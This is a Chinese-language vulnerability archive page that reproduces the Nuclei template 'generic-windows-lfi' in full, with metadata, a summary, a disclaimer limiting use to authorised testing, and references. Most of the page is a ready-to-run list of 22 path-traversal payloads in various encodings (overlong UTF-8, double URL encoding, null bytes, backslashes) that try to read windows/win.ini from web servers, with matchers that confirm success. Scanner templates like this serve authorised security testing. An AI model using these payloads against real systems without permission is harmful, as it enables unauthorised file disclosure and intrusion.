---
title: 'generic-windows-lfi: Windows - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: generic-windows-lfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-windows-lfi.yaml
biupoc_url: https://poc.biu.life/ti/9DqmdhIRpIu5p3CGoNda4h4qQ8wZK6YhxRLS97FenVOqLDgJwxTfEPBinpEklaPOAavc_UuFjNHEMPvET8Eq9RftCI_9yw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-windows-lfi.yaml
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://www.gracefulsecurity.com/path-traversal-cheat-sheet-windows/
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://sushant747.gitbooks.io/total-oscp-guide/content/local_file_inclusion.html
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://medium.com/@subhash_pathak/understanding-local-file-inclusion-lfi-a-comprehensive-guide-eda3c20d5a7e
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.invicti.com/blog/web-security/local-file-inclusion-vulnerability
---

# generic-windows-lfi: Windows - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9DqmdhIRpIu5p3CGoNda4h4qQ8wZK6YhxRLS97FenVOqLDgJwxTfEPBinpEklaPOAavc_UuFjNHEMPvET8Eq9RftCI_9yw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：generic-windows-lfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Windows is vulnerable to local file inclusion because of searches for /windows/win.ini on passed URLs.

## PoC

```yaml
id: generic-windows-lfi

info:
  name: Windows - Local File Inclusion
  author: mesaglio,sushantkamble,ritikchaddha
  severity: high
  description: |
    Windows is vulnerable to local file inclusion because of searches for /windows/win.ini on passed URLs.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 22
  tags: azure,windows,lfi,generic,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5cwindows/win.ini"
        - "/./../../../../../../../../../../windows/win.ini"
        - "/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/windows/win.ini"
        - "/.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./windows/win.ini"
        - "/%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2ewindows/win.ini"
        - "/%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows/win.ini"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini"
        - "/?redirect=..%2f..%2f..%2f..%2fwindows/win.ini"
        - "/?page=..%2f..%2f..%2f..%2f..%2fwindows/win.ini"
        - "/?url=..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini"
        - "/..///////..////..//////windows/win.ini"
        - "/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../windows/win.ini"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini%00"
        - "/index.php?page=windows/win.ini"
        - "/index.php?page=windows/win.ini%00"
        - "/index.php?page=../../windows/win.ini"
        - "/index.php?page=....//....//windows/win.ini"
        - "/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/windows/win.ini"
        - "/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/windows/win.ini"
        - "/../../../../../../../../../windows/win.ini"
        - "/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini"

    stop-at-first-match: true
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 4a0a00473045022064729254146130888cffa96f92b740ef96c9a1699d3cebe54e949698d846f581022100bb1936bf9ad769b512db311a584e5df7f0208b08628839fe70839102b9dba890:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-windows-lfi-windows-local-file-inclusion.yaml`](../../pocs/2025/2025_generic-windows-lfi-windows-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-windows-lfi.yaml
- https://gist.github.com/korrosivesec/a339e376bae22fcfb7f858426094661e
- https://www.gracefulsecurity.com/path-traversal-cheat-sheet-windows/
- https://security.stackexchange.com/questions/211594/local-file-inclusion-post-exploitation
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://sushant747.gitbooks.io/total-oscp-guide/content/local_file_inclusion.html
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://medium.com/@subhash_pathak/understanding-local-file-inclusion-lfi-a-comprehensive-guide-eda3c20d5a7e
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.invicti.com/blog/web-security/local-file-inclusion-vulnerability
